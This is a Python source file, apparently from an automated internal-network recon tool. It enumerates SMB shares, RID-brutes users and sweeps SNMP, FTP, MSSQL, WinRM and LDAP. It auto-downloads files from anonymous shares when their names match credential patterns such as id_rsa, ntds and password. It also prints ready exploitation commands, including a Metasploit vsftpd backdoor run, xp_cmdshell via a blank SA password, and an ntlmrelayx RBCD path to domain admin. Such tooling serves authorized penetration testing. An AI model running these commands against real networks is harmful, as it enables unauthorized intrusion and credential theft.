    ".txt", ".log", ".bak", ".old", ".backup",
    "id_rsa", "id_ecdsa", "id_ed25519", "ntds", "sam", "system", "security",
    "password", "passwd", "credentials", "creds", "secret",
)


def _spider_readable_shares(
    ip: str, hostname: str, share_output: str, ctx: ReconContext
) -> None:
    """Spider readable non-default shares found via null/anonymous session."""
    readable: List[str] = []
    in_share_table = False
    for line in share_output.split("\n"):
        if re.search(r"Share\s+Permissions\s+Remark", line, re.I):
            in_share_table = True
            continue
        if not in_share_table:
            continue
        m = re.match(r"^\s*(?:SMB\s+[\d.]+\s+\d+\s+\S+\s+)?(\w[\w\$._-]*)\s+(?:READ|WRITE|READ,\s*WRITE)", line, re.I)
        if not m:
            continue
        share_name = m.group(1).strip()
        if share_name.lower() in DEFAULT_SHARES:
            continue
        readable.append(share_name)

    if not readable:
        return

    subsection(f"Share Spider — {hostname} ({ip}) [null session]")
    finding(Severity.HIGH, f"Anonymous READ access on {len(readable)} non-default share(s): {', '.join(readable)}")

    spider_dir = ctx.get_output_path("smb", "shares")
    hv_files_found: List[str] = []

    for share in readable:
        info(f"Spidering \\\\{ip}\\{share} ...")
        share_out_dir = spider_dir / ip / share
        share_out_dir.mkdir(parents=True, exist_ok=True)

        ls_out = run_cmd(
            f'smbclient "//{safe_cmd_arg(ip)}/{safe_cmd_arg(share)}" -N -c "recurse ON; ls" 2>/dev/null',
            quiet=True,
            timeout=45,
            save_to=str(share_out_dir / "listing.txt"),
            ctx=ctx
        )

        if not ls_out.strip() or "NT_STATUS" in ls_out:
            dim(f"  {share}: listing failed or empty")
            continue

        file_lines = [l for l in ls_out.split("\n") if re.search(r"\s+[ADHRST]+\s+\d+", l)]
        info(f"  {share}: {len(file_lines)} entries")

        share_hv: List[str] = []
        for line in ls_out.split("\n"):
            fname_match = re.search(r"^\s+(.+?)\s+[ADHRST]+\s+\d+", line)
            if not fname_match:
                continue
            fname = fname_match.group(1).strip()
            fname_lower = fname.lower()
            is_hv = any(fname_lower.endswith(ext) or ext in fname_lower for ext in HV_EXTENSIONS)
            if is_hv:
                share_hv.append(f"\\\\{ip}\\{share}\\{fname}")
                print(f"    {Colors.R}[HV]{Colors.NC} {fname}")

        hv_files_found.extend(share_hv)

        if 0 < len(file_lines) <= 50:
            download_dir = share_out_dir / "files"
            download_dir.mkdir(parents=True, exist_ok=True)
            info(f"  Auto-downloading {share} ({len(file_lines)} files) → {download_dir}")
            run_cmd(
                f'smbclient "//{safe_cmd_arg(ip)}/{safe_cmd_arg(share)}" -N -c '
                f'"lcd {safe_cmd_arg(str(download_dir))}; recurse ON; prompt OFF; mget *" 2>/dev/null',
                quiet=True,
                timeout=120,
                ctx=ctx
            )
        elif len(file_lines) > 50:
            dim(f"  {share}: {len(file_lines)} files — listing saved, download manually")
            dim(f"  smbclient '//{ip}/{share}' -N -c 'lcd /tmp; recurse ON; prompt OFF; mget *'")

    if hv_files_found:
        hv_path = ctx.get_output_path("smb", "high_value_files.txt")
        hv_path.write_text("\n".join(hv_files_found))
        finding(Severity.CRITICAL, f"{len(hv_files_found)} HIGH-VALUE file(s) found in null-auth shares → {hv_path}")
        for f_path in hv_files_found[:10]:
            print(f"    {Colors.R}→{Colors.NC} {f_path}")
        if len(hv_files_found) > 10:
            dim(f"    ...and {len(hv_files_found) - 10} more — see {hv_path}")
    else:
        dim(f"  No high-value files detected in accessible shares (check listing manually)")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 6 — SMB DEEP DIVE
# ═══════════════════════════════════════════════════════════════════════════

def smb_deep_dive(ctx: ReconContext) -> None:
    """Perform deep SMB enumeration on hosts with port 445 open."""
    section("STEP 6 — SMB Deep Dive")

    smb_hosts = [ip for ip, h in ctx.network_map.hosts.items() if h.has_smb]
    info(f"SMB open on {len(smb_hosts)} hosts")

    for ip in smb_hosts:
        host = ctx.network_map.hosts[ip]
        subsection(f"{host.hostname} ({ip}) [{host.role.value}]")

        if host.signing is False:
            finding(Severity.HIGH, f"{ip} ({host.hostname}) — SMB Signing DISABLED → NTLM relay possible")

        null_out = run_cmd_with_retry(
            f"nxc smb {safe_cmd_arg(ip)} -u '' -p '' --shares",
            save_to=ctx.get_output_path("smb", f"{ip}_null_shares.txt"),
            timeout=30,
            ctx=ctx
        )
        run_cmd_with_retry(
            f"nxc smb {safe_cmd_arg(ip)} -u 'guest' -p '' --shares",
            save_to=ctx.get_output_path("smb", f"{ip}_guest_shares.txt"),
            timeout=30,
            ctx=ctx
        )

        host_unreachable = (
            not null_out.strip()
            or is_network_timeout(null_out)
        )
        if host_unreachable and not null_out.strip():
            warn(f"{host.hostname} ({ip}) — SMB unreachable (timeout/refused), skipping deep enum")
            continue

        if "smbv1:true" in null_out.lower() or "(smb1:true)" in null_out.lower():
            finding(Severity.MEDIUM, f"SMBv1 ENABLED on {ip} ({host.hostname}) — legacy protocol, expanded attack surface")

        _spider_readable_shares(ip, host.hostname, null_out, ctx)

        subsection(f"User Enum — {host.hostname}")
        rpc_out = run_cmd_with_retry(
            f'rpcclient -U "" -N {safe_cmd_arg(ip)} -c "enumdomusers" 2>&1',
            save_to=ctx.get_output_path("smb", f"{ip}_rpc_users.txt"),
            timeout=30,
            ctx=ctx
        )

        if is_network_timeout(rpc_out):
            warn(f"rpcclient timed out on {ip} — skipping user enum for this host")
        else:
            users = []
            if "user:[" in rpc_out:
                users = re.findall(r"user:\[([\w._-]+)\]", rpc_out)
                found(f"rpcclient: {len(users)} users — {', '.join(users[:8])}")
                if len(users) > 8:
                    dim(f"    ...and {len(users) - 8} more")
                ctx.get_output_path("smb", f"{ip}_users_clean.txt").write_text("\n".join(users))

        if tool_exists("smbmap"):
            smbmap_out = run_cmd(
                f"smbmap -H {safe_cmd_arg(ip)} 2>/dev/null",
                quiet=True,
                timeout=30,
                save_to=ctx.get_output_path("smb", f"{ip}_smbmap.txt"),
                ctx=ctx
            )
            meaningful = [
                l for l in smbmap_out.split("\n")
                if any(x in l for x in ["READ", "WRITE", "Disk", "NO ACCESS"]) and "SMBMap" not in l
            ]
            if meaningful:
                subsection(f"smbmap — {host.hostname}")
                for l in meaningful:
                    print(f"    {Colors.DIM}{l}{Colors.NC}")

        if host.is_dc or host.role == HostRole.SERVER:
            if not ctx.opsec.should_skip_tool("enum4linux-ng") and tool_exists("enum4linux-ng"):
                subsection(f"enum4linux-ng — {host.hostname}")
                e4l_out = run_cmd(
                    f"enum4linux-ng -A {safe_cmd_arg(ip)} 2>&1",
                    save_to=ctx.get_output_path("smb", f"{ip}_enum4linux.txt"),
                    timeout=300,
                    ctx=ctx
                )
                if e4l_out and not is_fqdn(ctx.network_map.domain):
                    for pattern in [
                        r"Long domain name is:\s+([\w.-]+)",
                        r"DNS domain:\s+([\w.-]+)",
                        r"FQDN:\s+([\w.-]+)",
                    ]:
                        m = re.search(pattern, e4l_out, re.I)
                        if m and is_fqdn(m.group(1)):
                            new_domain = m.group(1).strip().lower()
                            if new_domain != ctx.network_map.domain:
                                info(f"FQDN backfilled from enum4linux-ng: {Colors.W}{new_domain}{Colors.NC}")
                                ctx.network_map.domain = new_domain
                                for h2 in ctx.network_map.hosts.values():
                                    h2.domain = new_domain
                            break


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 6b — RID BRUTE FORCE
# ═══════════════════════════════════════════════════════════════════════════

def rid_brute(ctx: ReconContext) -> None:
    """Perform RID brute force for user enumeration."""
    section("STEP 6b — RID Brute Force (Unauthenticated User Enumeration)")

    smb_hosts = [ip for ip, h in ctx.network_map.hosts.items() if h.has_smb]
    if not smb_hosts:
        warn("No SMB hosts — skipping RID brute")
        return

    dc_hosts = [ip for ip in smb_hosts if ctx.network_map.hosts[ip].is_dc]
    non_dc_hosts = [ip for ip in smb_hosts if not ctx.network_map.hosts[ip].is_dc]
    ordered_hosts = dc_hosts + non_dc_hosts

    all_rid_users: List[str] = []
    dc_succeeded = False

    for ip in ordered_hosts:
        host = ctx.network_map.hosts[ip]

        if dc_succeeded:
            dim(f"Skipping {host.hostname} ({ip}) — DC already returned full user list")
            continue

        subsection(f"RID Brute — {host.hostname} ({ip}) [{host.role.value}]")

        info("Method 1: impacket-lookupsid (RIDs 500-5000)...")
        sid_out = run_impacket_script(
            "lookupsid",
            f"'{ctx.network_map.domain}/'@{safe_cmd_arg(ip)} -no-pass",
            out_file=str(ctx.get_output_path("smb", f"{ip}_lookupsid.txt")),
            timeout=120,
            venv_path=ctx.network_map.impacket_venv_path,
            ctx=ctx
        )

        users_found: List[str] = []
        groups_found: List[str] = []

        if sid_out:
            for line in sid_out.split("\n"):
                m = re.search(
                    r"\[?(\d+)\]?:\s+[\w\\.-]+\\([\w._-]+)\s+\((SidTypeUser|SidTypeGroup|SidTypeAlias)\)",
                    line
                )
                if m:
                    rid, name, sid_type = m.group(1), m.group(2), m.group(3)
                    if "User" in sid_type:
                        users_found.append(name)
                        print(f"    {Colors.G}[RID {rid}]{Colors.NC} {Colors.W}{name}{Colors.NC} (User)")
                    else:
                        groups_found.append(name)
                        print(f"    {Colors.C}[RID {rid}]{Colors.NC} {name} (Group)")

        if users_found:
            # Strip machine accounts and always-revoked at write time so that
            # kerberos_enum disk reads never re-introduce them.
            ALWAYS_REVOKED = {"krbtgt", "guest"}
            users_found = sorted(
                u for u in set(users_found)
                if not u.endswith("$") and u.lower() not in ALWAYS_REVOKED
            )
            groups_found = sorted(set(groups_found))
            found(f"lookupsid: {len(users_found)} users, {len(groups_found)} groups")
            all_rid_users.extend(users_found)
            ctx.get_output_path("smb", f"{ip}_rid_users.txt").write_text("\n".join(users_found))
            ctx.get_output_path("smb", f"{ip}_rid_groups.txt").write_text("\n".join(groups_found))
            if host.is_dc:
                dc_succeeded = True
        else:
            if sid_out == "":
                pass
            elif is_expected_auth_failure(sid_out):
                dim(f"lookupsid blocked on {ip} — null session denied by target")
            else:
                warn(f"lookupsid returned no results on {ip}")

            info("Method 2: nxc --rid-brute fallback...")
            cme_rid = run_cmd(
                f"nxc smb {safe_cmd_arg(ip)} -u '' -p '' --rid-brute 5000 2>&1",
                quiet=True,
                save_to=ctx.get_output_path("smb", f"{ip}_cme_rid.txt"),
                timeout=120,
                ctx=ctx
            )

            if is_expected_auth_failure(cme_rid):
                dim(f"nxc --rid-brute blocked on {ip} — anonymous RID brute not allowed")
            elif "traceback" in cme_rid.lower():
                warn(f"nxc --rid-brute crashed on {ip} — output saved")
            else:
                for line in cme_rid.split("\n"):
                    m = re.search(r"SidTypeUser\s+([\w._-]+)", line)
                    if m:
                        users_found.append(m.group(1))

                if users_found:
                    users_found = sorted(u for u in set(users_found) if not u.endswith("$"))
                    all_rid_users.extend(users_found)
                    found(f"nxc RID brute: {len(users_found)} users")

        ctx.opsec.sleep(1)

    all_rid_users = sorted(set(all_rid_users))
    if all_rid_users:
        existing = ctx.network_map.valid_users
        ALWAYS_REVOKED = {"krbtgt", "guest"}
        merged = sorted(
            u for u in set(existing + all_rid_users)
            if u.lower() not in ALWAYS_REVOKED
        )
        ctx.network_map.valid_users = merged
        ctx.get_output_path("kerberos", "all_valid_users.txt").write_text("\n".join(merged))
        info(f"Total users after RID brute: {Colors.W}{len(merged)}{Colors.NC}")

        hv_patterns = ["admin", "administrator", "service", "svc", "backup", "sql", "exchange", "web", "mail", "help", "support", "it", "root", "operator"]
        hv_users = [u for u in all_rid_users if any(p in u.lower() for p in hv_patterns)]
        if hv_users:
            finding(Severity.HIGH, f"High-value usernames found: {', '.join(hv_users[:10])}")
    else:
        dim("RID brute yielded no results — null sessions blocked on all hosts")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 6d — LINUX HOST ENUMERATION + RDP CERT + WINRM ANON
# ═══════════════════════════════════════════════════════════════════════════

def linux_enum(ctx: ReconContext) -> None:
    """Enumerate Linux hosts — banner grab, SSH version, service fingerprint."""
    linux_hosts = [ip for ip, h in ctx.network_map.hosts.items() if h.role == HostRole.LINUX]
    if not linux_hosts:
        return

    section("STEP 6d — Linux Host Enumeration")

    for ip in linux_hosts:
        host = ctx.network_map.hosts[ip]
        subsection(f"Linux — {ip}")

        raw_banner = run_cmd(
            f"nc -w 3 {safe_cmd_arg(ip)} 22 </dev/null 2>/dev/null",
            quiet=True, timeout=6, ctx=ctx
        )

        ssh_id_line = ""
        if raw_banner.strip():
            for line in raw_banner.splitlines():
                if line.startswith("SSH-"):
                    ssh_id_line = line.strip()
                    break

        if not ssh_id_line:
            nmap_banner_out = run_cmd(
                f"nmap -p 22 --script banner {safe_cmd_arg(ip)} -Pn 2>/dev/null",
                quiet=True, timeout=15, ctx=ctx
            )
            for line in nmap_banner_out.splitlines():
                line_stripped = line.strip().lstrip("|_ ")
                if line_stripped.startswith("SSH-") or "OpenSSH" in line_stripped:
                    ssh_id_line = line_stripped.strip()
                    break
            raw_banner = nmap_banner_out

        if ssh_id_line:
            info(f"SSH banner: {Colors.W}{ssh_id_line[:80]}{Colors.NC}")
            ctx.get_output_path("smb", f"{ip}_linux_banner.txt").write_text(raw_banner)

            m = re.search(r"SSH-[\d.]+-OpenSSH_([\d.]+)", ssh_id_line)
            if m:
                ver = m.group(1)
                try:
                    major, minor = (int(ver.split(".")[0]),
                                    int(ver.split(".")[1]) if "." in ver else 0)
                    if major < 8 or (major == 8 and minor < 5):
                        finding(Severity.MEDIUM,
                                f"OpenSSH {ver} on {ip} — check for CVE-2023-38408, "
                                f"user enum (CVE-2018-15473)")
                except (ValueError, IndexError):
                    pass
        else:
            dim(f"  SSH banner not retrieved from {ip}")

        extra_ports = [p for p in host.ports if p != 22]
        if not extra_ports:
            nmap_out = run_cmd(
                f"nmap -p 21,23,25,80,443,3306,5432,6379,8080,8443,27017 {safe_cmd_arg(ip)} "
                f"--open -Pn -T4 2>/dev/null",
                quiet=True, timeout=30,
                save_to=ctx.get_output_path("smb", f"{ip}_linux_ports.txt"),
                ctx=ctx
            )
            new_open = re.findall(r"(\d+)/tcp\s+open", nmap_out)
            if new_open:
                info(f"Additional open ports: {', '.join(new_open)}")
                finding(Severity.MEDIUM,
                        f"Linux host {ip} has exposed services: {', '.join(new_open)}")
                for p in new_open:
                    host.ports.append(int(p))

        nmap_svc = run_cmd(
            f"nmap -p {','.join(map(str, host.ports))} -sV --version-intensity 3 "
            f"{safe_cmd_arg(ip)} -Pn 2>/dev/null",
            quiet=True, timeout=30,
            save_to=ctx.get_output_path("smb", f"{ip}_linux_services.txt"),
            ctx=ctx
        )
        for line in nmap_svc.split("\n"):
            if "/tcp" in line and "open" in line:
                print(f"    {Colors.G}→{Colors.NC}  {line.strip()}")

        ssh_auth = run_cmd(
            f"ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=4 "
            f"-o PasswordAuthentication=no root@{safe_cmd_arg(ip)} 2>&1 | head -3",
            quiet=True, timeout=8, ctx=ctx
        )
        if "publickey" in ssh_auth.lower():
            dim(f"  SSH: key-only auth (password auth disabled)")
        elif "password" in ssh_auth.lower() or "keyboard-interactive" in ssh_auth.lower():
            finding(Severity.MEDIUM,
                    f"SSH password auth ENABLED on {ip} — spray possible once user list confirmed")

        ipv6_hosts = ctx.network_map.mitm6_conditions.get("hosts", [])
        if ipv6_hosts:
            arping_out = run_cmd(
                f"arping -c 1 -I {safe_cmd_arg(ctx.interface)} {safe_cmd_arg(ip)} 2>/dev/null",
                quiet=True, timeout=5, ctx=ctx
            )
            mac_match = re.search(r"\[([0-9a-f:]{17})\]", arping_out, re.I)
            if mac_match:
                mac = mac_match.group(1).lower()
                info(f"MAC: {Colors.W}{mac}{Colors.NC} — check if matches IPv6 link-local EUI-64")

    # RDP cert extraction + WinRM anon — all hosts with those ports
    rdp_hosts = [(ip, h) for ip, h in ctx.network_map.hosts.items() if 3389 in h.ports]
    winrm_hosts = [(ip, h) for ip, h in ctx.network_map.hosts.items()
                   if 5985 in h.ports or 47001 in h.ports]

    if rdp_hosts:
        subsection("RDP Certificate Extraction")
        for ip, host in rdp_hosts:
            rdp_cert_extract(ip, ctx)

    if winrm_hosts:
        subsection("WinRM Anonymous Test")
        for ip, host in winrm_hosts:
            if not host.is_dc:
                winrm_anon_test(ip, ctx)


def rdp_cert_extract(ip: str, ctx: "ReconContext") -> None:
    """Extract RDP TLS certificate — reveals real hostname and domain membership."""
    out = run_cmd(
        f"echo Q | openssl s_client -connect {safe_cmd_arg(ip)}:3389 "
        f"-starttls rdp 2>/dev/null | openssl x509 -noout -subject -issuer -dates 2>/dev/null",
        quiet=True, timeout=10, ctx=ctx,
        save_to=ctx.get_output_path("rdp", f"{ip}_cert.txt")
    )
    if out.strip():
        info(f"RDP cert ({ip}):")
        for line in out.strip().splitlines()[:6]:
            print(f"    {Colors.DIM}{line.strip()}{Colors.NC}")
        # Extract CN for hostname correlation
        m_cn = re.search(r"CN\s*=\s*([^,/\n]+)", out, re.I)
        if m_cn:
            cert_cn = m_cn.group(1).strip()
            finding(Severity.INFO, f"RDP cert CN: {cert_cn} on {ip} — hostname confirmed")
            # Update hostname if we only had IP
            host = ctx.network_map.hosts.get(ip)
            if host and (not host.hostname or host.hostname == ip):
                host.hostname = cert_cn


def winrm_anon_test(ip: str, ctx: "ReconContext") -> None:
    """Test WinRM for anonymous/unauthenticated access."""
    out = run_cmd(
        f"curl -s --connect-timeout 5 http://{safe_cmd_arg(ip)}:5985/wsman 2>/dev/null | head -c 500",
        quiet=True, timeout=8, ctx=ctx
    )
    if re.search(r"wsman|WSMan|soap|envelope", out, re.I):
        finding(Severity.MEDIUM, f"WinRM responding on {ip}:5985 — test anonymous access")
        dim(f"  evil-winrm -i {ip} -u '' -p '' 2>&1 | head -5")
        ewrm = run_cmd(
            f"curl -s --connect-timeout 5 -X POST http://{safe_cmd_arg(ip)}:5985/wsman "
            f"-H 'Content-Type: application/soap+xml;charset=UTF-8' "
            f"-d '<s:Envelope xmlns:s=\"http://www.w3.org/2003/05/soap-envelope\"/>' 2>/dev/null | head -c 200",
            quiet=True, timeout=8, ctx=ctx
        )
        if re.search(r"Fault|OperationTimeout|InvalidSelectors", ewrm, re.I):
            dim(f"  WinRM responding to SOAP — credential test: nxc winrm {ip} -u administrator -p ''")
        elif re.search(r"Unauthorized|401", ewrm, re.I):
            dim(f"  WinRM requires auth (expected) — use creds when available")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 6c — SNMP SWEEP
# ═══════════════════════════════════════════════════════════════════════════

SNMP_OIDS = {
    "system_info": "1.3.6.1.2.1.1",
    "interfaces": "1.3.6.1.2.1.2",
    "arp_table": "1.3.6.1.2.1.4.22",
    "routing_table": "1.3.6.1.2.1.4.24",
    "software_list": "1.3.6.1.2.1.25.6.3",
    "processes": "1.3.6.1.2.1.25.4.2",
    "users": "1.3.6.1.4.1.77.1.2.25",
}


def snmp_sweep(ctx: ReconContext) -> None:
    """Perform SNMP sweep for information disclosure."""
    section("STEP 6c — SNMP Sweep")

    snmp_hosts = [ip for ip, h in ctx.network_map.hosts.items() if 161 in h.ports]
    found_any = False

    for ip in snmp_hosts:
        for community in SNMP_COMMUNITIES:
            test = run_cmd(
                f"snmpwalk -v2c -c {safe_cmd_arg(community)} -t 2 -r 1 {safe_cmd_arg(ip)} 1.3.6.1.2.1.1.1.0 2>/dev/null",
                quiet=True,
                timeout=6,
                ctx=ctx
            )
            if "STRING" in test or "INTEGER" in test:
                found(f"SNMP {community}@{ip} — community string works!")
                finding(Severity.MEDIUM, f"SNMP open: {ip} community='{community}'")
                found_any = True

                subsection(f"SNMP Full Dump — {ip} [{community}]")
                for oid_name, oid in SNMP_OIDS.items():
                    out_file = ctx.get_output_path("snmp", f"{ip}_{community}_{oid_name}.txt")
                    result = run_cmd(
                        f"snmpwalk -v2c -c {safe_cmd_arg(community)} -t 3 -r 1 {safe_cmd_arg(ip)} {oid} 2>/dev/null",
                        save_to=out_file,
                        quiet=True,
                        timeout=20,
                        ctx=ctx
                    )
                    if result.strip() and "No Such" not in result:
                        lines = [l for l in result.strip().split("\n") if l.strip()]
                        print(f"    {Colors.G}[{oid_name}]{Colors.NC} {len(lines)} entries")

                users_raw = run_cmd(
                    f"snmpwalk -v2c -c {safe_cmd_arg(community)} {safe_cmd_arg(ip)} 1.3.6.1.4.1.77.1.2.25 2>/dev/null",
                    quiet=True,
                    timeout=15,
                    ctx=ctx
                )
                snmp_users = re.findall(r'STRING:\s*"?([\w._-]+)"?', users_raw)
                if snmp_users:
                    found(f"SNMP users on {ip}: {', '.join(snmp_users)}")
                    existing = ctx.network_map.valid_users
                    ctx.network_map.valid_users = list(set(existing + snmp_users))

                break

    if not found_any:
        dim("No SNMP communities found on any host")

    # SNMP v3 detection — only on hosts that have port 161 open (fast UDP check first)
    # "Unknown security name" response confirms SNMPv3 is active even without valid creds
    snmp161_hosts = [ip for ip, h in ctx.network_map.hosts.items() if 161 in h.ports]
    if snmp161_hosts:
        found_v3: List[str] = []
        for ip in snmp161_hosts:
            v3_out = run_cmd(
                f"snmpwalk -v3 -u nouser -l noAuthNoPriv -t 2 -r 1 {safe_cmd_arg(ip)} "
                f"1.3.6.1.2.1.1.1.0 2>&1 | head -3",
                quiet=True, timeout=6, ctx=ctx
            )
            if re.search(r"Unknown security name|snmpEngineID|authenticationFailure", v3_out, re.I):
                found_v3.append(ip)
                finding(Severity.MEDIUM,
                        f"SNMPv3 detected on {ip} — engine ID exposed, investigate auth config")
        if found_v3:
            info(f"SNMPv3 hosts: {', '.join(found_v3)}")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 6e — FTP ANONYMOUS LOGIN
# ═══════════════════════════════════════════════════════════════════════════

def ftp_enum(ctx: ReconContext) -> None:
    """Test FTP anonymous login and spider accessible shares."""
    section("STEP 6e — FTP Anonymous Login")

    ftp_hosts = [ip for ip, h in ctx.network_map.hosts.items() if 21 in h.ports]
    if not ftp_hosts:
        dim("No FTP hosts found — skipping")
        return

    for ip in ftp_hosts:
        subsection(f"FTP — {ip}")

        # Test anonymous login
        anon_out = run_cmd(
            f"curl -s --connect-timeout 5 ftp://anonymous:anonymous@{safe_cmd_arg(ip)}/ 2>&1",
            quiet=True, timeout=15, ctx=ctx,
            save_to=ctx.get_output_path("ftp", f"{ip}_listing.txt")
        )

        if anon_out.strip() and not re.search(r"Login incorrect|530|refused|timed out", anon_out, re.I):
            finding(Severity.HIGH, f"FTP anonymous login allowed on {ip}")
            lines = [l for l in anon_out.strip().splitlines() if l.strip()]
            info(f"FTP root listing ({len(lines)} entries):")
            for line in lines[:20]:
                print(f"    {Colors.DIM}{line}{Colors.NC}")
            if len(lines) > 20:
                dim(f"  ... +{len(lines)-20} more (see ftp/{ip}_listing.txt)")

            # Check for sensitive files
            SENSITIVE = [r"\.txt$", r"\.cfg$", r"\.conf$", r"\.bak$", r"\.zip$",
                         r"pass", r"cred", r"backup", r"config", r"secret", r"key"]
            hits = [l for l in lines if any(re.search(p, l, re.I) for p in SENSITIVE)]
            if hits:
                finding(Severity.HIGH, f"Potentially sensitive files in FTP: {len(hits)} matches")
                for h in hits[:5]:
                    print(f"    {Colors.Y}→{Colors.NC} {h.strip()}")

            # Auto-download small files if any found
            if hits:
                info("Download with:")
                dim(f"  wget -m ftp://anonymous:anonymous@{ip}/")
        else:
            # Try banner grab even if login fails
            banner_out = run_cmd(
                f"echo '' | nc -w 3 {safe_cmd_arg(ip)} 21 2>/dev/null | head -3",
                quiet=True, timeout=8, ctx=ctx
            )
            if banner_out.strip():
                info(f"FTP banner: {banner_out.strip()[:80]}")
                # Check for vsftpd 2.3.4 (backdoor)
                if "vsftpd 2.3.4" in banner_out:
                    finding(Severity.CRITICAL, f"vsftpd 2.3.4 detected on {ip} — BACKDOOR (CVE-2011-2523)!")
                    dim(f"  Exploit: msfconsole -q -x 'use exploit/unix/ftp/vsftpd_234_backdoor; set RHOST {ip}; run'")
            dim("FTP anonymous login denied")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 6f — MSSQL UNAUTHENTICATED ENUM
# ═══════════════════════════════════════════════════════════════════════════

def mssql_enum(ctx: ReconContext) -> None:
    """Enumerate MSSQL instances without credentials."""
    section("STEP 6f — MSSQL Unauthenticated Enumeration")

    mssql_hosts = [ip for ip, h in ctx.network_map.hosts.items() if 1433 in h.ports]
    if not mssql_hosts:
        dim("No MSSQL hosts found — skipping")
        return

    for ip in mssql_hosts:
        subsection(f"MSSQL — {ip}")

        # nxc mssql with no auth
        nxc_out = run_cmd(
            f"nxc mssql {safe_cmd_arg(ip)} -u '' -p '' 2>&1",
            quiet=True, timeout=20, ctx=ctx,
            save_to=ctx.get_output_path("mssql", f"{ip}_nxc.txt")
        )
        if nxc_out.strip():
            for line in nxc_out.strip().splitlines()[:10]:
                print(f"    {Colors.DIM}{line}{Colors.NC}")

        # Check if SA login works (disabled by default but misconfigured in CTFs)
        sa_out = run_cmd(
            f"nxc mssql {safe_cmd_arg(ip)} -u 'sa' -p '' 2>&1",
            quiet=True, timeout=15, ctx=ctx
        )
        if "[+]" in sa_out and "sa" in sa_out:
            finding(Severity.CRITICAL, f"MSSQL SA with blank password on {ip} — xp_cmdshell RCE possible!")
            dim(f"  nxc mssql {ip} -u sa -p '' -x 'whoami'")

        # Nmap scripts for instance + version enum
        nmap_out = run_cmd(
            f"nmap -p 1433 --script ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password "
            f"--script-timeout 10s {safe_cmd_arg(ip)} -Pn 2>/dev/null",
            quiet=True, timeout=30, ctx=ctx,
            save_to=ctx.get_output_path("mssql", f"{ip}_nmap.txt")
        )
        # Parse version
        m_ver = re.search(r"Version:\s*(.+?)(?:\n|$)", nmap_out, re.I)
        m_inst = re.search(r"Instance name:\s*(\S+)", nmap_out, re.I)
        if m_ver:
            info(f"MSSQL version: {m_ver.group(1).strip()[:60]}")
        if m_inst:
            info(f"MSSQL instance: {m_inst.group(1)}")
        if "ms-sql-empty-password" in nmap_out and "credentials found" in nmap_out.lower():
            finding(Severity.CRITICAL, f"MSSQL empty-password account found on {ip}!")

        finding(Severity.MEDIUM, f"MSSQL found on {ip} — test with: nxc mssql {ip} -u sa -p ''")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 6g — LDAP SIGNING + CHANNEL BINDING CHECK
# ═══════════════════════════════════════════════════════════════════════════

def ldap_signing_check(ctx: ReconContext) -> None:
    """Check LDAP signing and channel binding enforcement.

    If LDAP signing is NOT required, ntlmrelayx --delegate-access can
    relay to LDAP to create computer accounts → RBCD → DA.
    This is one of the most valuable relay paths.
    """
    section("STEP 6g — LDAP Signing + Channel Binding")

    dc_ip = ctx.network_map.dc_ip
    if not dc_ip:
        dim("No DC found — skipping LDAP signing check")
        return

    subsection("LDAP Signing Enforcement")

    # nxc ldap check — fastest method
    nxc_out = run_cmd(
        f"nxc ldap {safe_cmd_arg(dc_ip)} -u '' -p '' 2>&1",
        quiet=True, timeout=15, ctx=ctx,
        save_to=ctx.get_output_path("ldap", "signing_check.txt")
    )
    if nxc_out.strip():
        for line in nxc_out.strip().splitlines()[:5]:
            print(f"    {Colors.DIM}{line}{Colors.NC}")

    signing_required = None

    # nxc ldap outputs signing status in different formats:
    # "signing:True"  → required
    # "signing:False" → not required  
    # "signing:None"  → not configured (= not required = relay viable)
    # "channel binding:No TLS cert" → channel binding not enforced
    if re.search(r"signing\s*:\s*True", nxc_out, re.I):
        signing_required = True
    elif re.search(r"signing\s*:\s*False|signing\s*:\s*None", nxc_out, re.I):
        signing_required = False

    # Also check channel binding from same output
    channel_binding_enforced = bool(
        re.search(r"channel.binding\s*:\s*(?!No TLS|None|False)", nxc_out, re.I)
        and not re.search(r"channel.binding\s*:\s*(?:No TLS|None|False)", nxc_out, re.I)
    )

    # Try ldapsearch-based fallback check
    unsigned_out = run_cmd(
        f"ldapsearch -x -H ldap://{safe_cmd_arg(dc_ip)} -b '' -s base "
        f"'(objectClass=*)' supportedSASLMechanisms 2>&1 | head -10",
        quiet=True, timeout=10, ctx=ctx
    )

    if signing_required is False:
        finding(Severity.CRITICAL,
                f"LDAP signing NOT required on {dc_ip} — "
                f"NTLM relay to LDAP viable → RBCD / computer account creation!")
        dim("  ntlmrelayx: --delegate-access -t ldap://DC_IP")
        dim("  Creates machine account → S4U2Self+Proxy → impersonate any user on DC")
        dim("  Full chain: responder → relay → addcomputer → rbcd → getTGT → winrm/psexec")
        if not channel_binding_enforced:
            finding(Severity.CRITICAL,
                    f"Channel binding also NOT enforced — LDAPS relay viable too!")
            dim("  ntlmrelayx: --delegate-access -t ldaps://DC_IP")
    elif signing_required is True:
        info("LDAP signing required — direct relay to LDAP blocked")
        subsection("LDAPS Channel Binding Check")
        # Re-check channel binding from existing nxc output or fresh query
        cb_out = nxc_out
        if "channel" not in cb_out.lower():
            cb_out = run_cmd(
                f"nxc ldap {safe_cmd_arg(dc_ip)} -u '' -p '' "
                f"--kdcHost {safe_cmd_arg(dc_ip)} 2>&1 | head -5",
                quiet=True, timeout=15, ctx=ctx
            )
        if re.search(r"channel.binding\s*:\s*(?:No TLS|None|False)", cb_out, re.I):
            finding(Severity.HIGH,
                    f"LDAP signing required BUT channel binding NOT enforced on {dc_ip} "
                    f"— relay to LDAPS still viable!")
            dim("  ntlmrelayx: --delegate-access -t ldaps://DC_IP")
        else:
            info("LDAP signing + channel binding both enforced — LDAP relay paths blocked")
    else:
        # Manual check using raw ldap connection
        dc_str = ",DC=".join(ctx.network_map.domain.split("."))
        plain_bind = run_cmd(
            f"ldapsearch -x -H ldap://{safe_cmd_arg(dc_ip)} "
            f"-b 'DC={dc_str}' "
            f"-s base '(objectClass=*)' 2>&1 | grep -i 'result' | head -3",
            quiet=True, timeout=10, ctx=ctx
        )
        if "result: 0" in plain_bind.lower():
            finding(Severity.HIGH,
                    f"LDAP unsigned bind succeeded on {dc_ip} — signing likely not enforced")
